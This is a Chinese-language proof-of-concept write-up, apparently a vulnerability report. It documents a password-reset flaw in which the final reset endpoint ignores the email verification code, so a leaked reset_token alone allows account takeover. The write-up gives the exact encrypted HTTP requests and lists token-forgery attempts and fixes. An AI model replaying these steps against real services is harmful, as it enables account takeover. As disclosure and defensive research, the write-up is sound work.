# 前置：
#  - 自有邮箱 self@example.com（能收码）
#  - 极验 v3 validate（发码接口强制，可用无头 Chromium 自动解）
#  - 请求体 = RSA-OAEP-SHA256 信封：{"data": "<base64>"}；加密脚本 ybenc.py（客户端实现）
#  - 通道：经 EdgeOne 回源 IP + Host: <目标域名>，Connection: close（规避坏 pod）

## 1) 发重置码
POST /mapi/user/public/v1/email-code-send-en HTTP/2
Host: <TARGET>
Content-Type: application/json

{"data":"<RSA-OAEP({\"captcha_type\":\"geetest\",\"geetest_challenge\":\"...\",\"geetest_validate\":\"...\",\"geetest_seccode\":\"...\",\"email\":\"self@example.com\",\"lang\":\"en-US\",\"email_type\":\"email_type_find_password\"})>"}

# -> {"code":0,"data":null,"message":"success"}

## 2) 用真实邮件码换 reset_token
POST /mapi/user/public/v1/user-certifications HTTP/2
Host: <TARGET>
Content-Type: application/json

{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"self@example.com\",\"verify_code\":\"<邮件6位码>\"})>"}

# -> {"code":0,"data":{"reset_token":"72657365...d41d8cd98f00b204e9800998ecf8427e"}}
# token 明文结构：hex( "reset_email:" + email + "_" + <19位纳秒时间戳> + "_4" + md5("").hexdigest() )
#   => 可离线解析出 email 与时间，但服务端按精确串查表，伪造无效

## 3) 决定性一步：verify_code 故意填错
POST /mapi/user/public/v2/reset-password HTTP/2
Host: <TARGET>
Content-Type: application/json

{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"self@example.com\",\"verify_code\":\"999999\",\"password\":\"<NEW_PASSWORD>\",\"reset_token\":\"<步骤2 token>\"})>"}
# -> {"code":0,"data":null,"message":"success"}      # 错误验证码被完全忽略

## 4) 证明真实生效（否则是假成功）
POST /mapi/user/public/v2/password-auth  {"type":"email","email":"self@example.com","password":"<REDACTED>"}
# -> {"code":0,"data":{"next":2,...}}                 # 新口令可登录
# 旧口令同请求 -> {"code":20000103,...}                # 旧口令失效

## 5) 对照 / 边界
# 5a 新密码 = 旧密码（验证码仍填错） -> {"code":20000056,"message":"The new password should be different from the old password"}
#    => token 被接受；且失败不消耗，同一 token 在 TTL 内可继续提交
#    => 重复尝试后正确码/错误码多次提交，token 仍有效
# 5b 离线伪造 token -> {"code":20012037,"message":"invalid reset token"}
#    试过：ascii/raw md5 尾串、去尾串、毫秒时间戳、未注册邮箱、md5(email)/md5("4")、
#          改 1 个 hex 位、截断、加长、ns±1ns、后缀 _41/_42/_4a/_4f/1/空 —— 全 20012037
# 5c 有效 token + 请求里换 email 字段 -> 20012037（与 email 强绑定）
# 5d 换出口 IP 提交 -> 20000056（不是 IP 绑定）

## 结论与利用面
#  - reset_token 是纯 bearer 凭据；verify_code 在终态接口形同虚设
#  - 真正的风险：token 泄露（响应被记录/日志/共享设备/Referer）即可无验证码接管
#  - 修复方向：终态接口独立校验验证码或一次性票据；token 失败即失效；缩短 TTL